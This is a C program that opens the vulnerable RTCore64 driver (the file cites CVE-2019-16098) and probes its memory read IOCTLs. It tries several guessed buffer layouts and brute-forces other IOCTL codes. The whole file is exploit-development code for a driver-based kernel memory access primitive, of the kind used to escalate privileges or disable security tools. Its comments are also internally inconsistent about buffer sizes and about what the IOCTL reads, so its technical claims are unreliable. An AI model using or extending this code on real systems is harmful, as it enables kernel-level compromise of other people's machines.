#include <windows.h>
#include <stdio.h>
#include <stdint.h>
#pragma comment(lib, "advapi32.lib")

/* RTCore64 v14.0 uses a simpler buffer for the memory R/W IOCTLs.
 * The key insight: 0x80002048 = read byte/word/dword at a physical address.
 * The buffer is just: [address:8][size:4][value:4] with some padding. */

#define IOCTL_READ_PHYS  0x80002048
#define IOCTL_WRITE_PHYS 0x8000204C

#pragma pack(push, 1)
/* Try multiple known RTCore buffer layouts */

/* Layout A: kdmapper-style (40 bytes) */
struct BufA {
    UCHAR  pad0[8];     /* 0x00 */
    UCHAR  pad1[8];     /* 0x08 */
    UINT64 addr;        /* 0x10 */
    UCHAR  pad2[4];     /* 0x18 */
    UINT32 size;        /* 0x1C */
    UINT32 value;       /* 0x20 */
    UCHAR  pad3[16];    /* 0x24 */
};

/* Layout B: CVE-2019-16098 (direct layout, 24 bytes) */
struct BufB {
    UINT64 addr;
    UINT32 offset;  /* unused, 0 */
    UINT32 size;    /* 1, 2, or 4 */
    UINT32 value;
    UINT32 pad;
};

/* Layout C: minimal */
struct BufC {
    UINT64 addr;
    UINT32 size;
    UINT32 value;
};

#pragma pack(pop)

int main() {
    HANDLE h = CreateFileA("\\\\.\\RTCore64", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    printf("Device: %p\n", h);
    if (h == INVALID_HANDLE_VALUE) return 1;

    /* Test Layout A */
    printf("\n--- Layout A (0x38 bytes) ---\n");
    for (uint64_t a = 0; a < 0x2000; a += 0x1000) {
        BufA buf = {};
        buf.addr = a;
        buf.size = 4;
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(h, IOCTL_READ_PHYS, &buf, sizeof buf, &buf, sizeof buf, &ret, NULL);
        printf("  0x%llX: ok=%d ret=%lu val=0x%08X\n", a, ok, ret, buf.value);
    }

    /* Test Layout B */
    printf("\n--- Layout B (24 bytes) ---\n");
    for (uint64_t a = 0; a < 0x2000; a += 0x1000) {
        BufB buf = {};
        buf.addr = a;
        buf.size = 4;
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(h, IOCTL_READ_PHYS, &buf, sizeof buf, &buf, sizeof buf, &ret, NULL);
        printf("  0x%llX: ok=%d ret=%lu val=0x%08X\n", a, ok, ret, buf.value);
    }

    /* Test Layout C */
    printf("\n--- Layout C (16 bytes) ---\n");
    for (uint64_t a = 0; a < 0x2000; a += 0x1000) {
        BufC buf = {};
        buf.addr = a;
        buf.size = 4;
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(h, IOCTL_READ_PHYS, &buf, sizeof buf, &buf, sizeof buf, &ret, NULL);
        printf("  0x%llX: ok=%d ret=%lu val=0x%08X\n", a, ok, ret, buf.value);
    }

    /* Test with different IOCTL codes in case 0x80002048 is wrong */
    printf("\n--- Other IOCTLs ---\n");
    uint32_t codes[] = { 0x8000200C, 0x80002010, 0x80002014, 0x80002018, 0x8000201C, 0x80002020, 0x80002024, 0x80002028, 0x8000202C, 0x80002030, 0x80002034, 0x80002040 };
    BufA buf = {};
    buf.addr = 0x1000;
    buf.size = 4;
    for (int i = 0; i < sizeof(codes)/sizeof(codes[0]); i++) {
        DWORD ret = 0;
        buf.value = 0;
        BOOL ok = DeviceIoControl(h, codes[i], &buf, sizeof buf, &buf, sizeof buf, &ret, NULL);
        printf("  IOCTL 0x%08X: ok=%d ret=%lu val=0x%08X\n", codes[i], ok, ret, buf.value);
    }

    CloseHandle(h);
    return 0;
}
